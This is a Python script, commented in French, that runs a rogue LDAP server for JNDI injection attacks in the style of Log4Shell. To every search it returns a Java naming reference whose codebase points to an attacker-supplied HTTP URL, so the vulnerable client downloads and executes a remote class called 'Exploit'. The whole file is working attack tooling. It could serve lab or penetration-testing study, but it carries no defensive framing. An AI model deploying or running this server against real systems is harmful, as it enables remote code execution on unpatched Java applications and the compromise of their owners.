#!/usr/bin/env python3
import socket
import sys

PORT = 1389
CODEBASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000/"
CLASSNAME = "Exploit"


#Encoder pour le protocole LDAP (BER)

def ber_len(n):
    if n < 0x80:
        return bytes([n])
    b = b""
    while n:
        b = bytes([n & 0xFF]) + b
        n >>= 8
    return bytes([0x80 | len(b)]) + b

def tlv(tag, val):
    return bytes([tag]) + ber_len(len(val)) + val

def enc_int(n):
    if n == 0:
        return tlv(0x02, b"\x00")
    b = b""
    while n:
        b = bytes([n & 0xFF]) + b
        n >>= 8
    if b[0] & 0x80:
        b = b"\x00" + b
    return tlv(0x02, b)

def octet(s):
    return tlv(0x04, s.encode() if isinstance(s, str) else s)

def msg(mid, op):
    return tlv(0x30, enc_int(mid) + op)

def ldap_result(tag, code=0):
    return tlv(tag, tlv(0x0A, bytes([code])) + octet("") + octet(""))

def attribute(name, values):
    return tlv(0x30, octet(name) + tlv(0x31, b"".join(octet(v) for v in values)))

def search_entry(mid, dn, attrs):
    body = octet(dn) + tlv(0x30, b"".join(attribute(n, v) for n, v in attrs))
    return msg(mid, tlv(0x64, body))


#Lecture des messages reçus 

def recvn(sock, n):
    buf = b""
    while len(buf) < n:
        c = sock.recv(n - len(buf))
        if not c:
            break
        buf += c
    return buf

def read_message(sock):
    t = recvn(sock, 1)
    if not t:
        return None, None
    l0 = recvn(sock, 1)[0]
    length = l0 if l0 < 0x80 else int.from_bytes(recvn(sock, l0 & 0x7F), "big")
    data = recvn(sock, length)
    idlen = data[1]
    mid = int.from_bytes(data[2:2 + idlen], "big")
    return mid, data[2 + idlen]


#Logique du serveur LDAP malveillant 

def handle(conn, addr):
    print(f"[ldap] connexion de {addr[0]}:{addr[1]}")
    while True:
        mid, op = read_message(conn)
        if mid is None:
            break

        if op == 0x60:                       
            conn.sendall(msg(mid, ldap_result(0x61)))
        elif op == 0x63:                     
            attrs = [
                ("objectClass",   ["javaNamingReference"]),
                ("javaClassName", [CLASSNAME]),
                ("javaCodeBase",  [CODEBASE]),
                ("javaFactory",   [CLASSNAME]),
            ]
            conn.sendall(search_entry(mid, "cn=Exploit", attrs))
            conn.sendall(msg(mid, ldap_result(0x65)))   
            print(f"[ldap] reference envoyee -> {CODEBASE}{CLASSNAME}.class")
        elif op == 0x42:                    
            break
        else:
            break
    conn.close()


def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", PORT))
    s.listen(5)
    print(f"[ldap] en ecoute sur 0.0.0.0:{PORT} -> {CODEBASE}{CLASSNAME}.class")
    while True:
        conn, addr = s.accept()
        try:
            handle(conn, addr)
        except Exception as e:
            print("[ldap] erreur:", e)


if __name__ == "__main__":
    main()
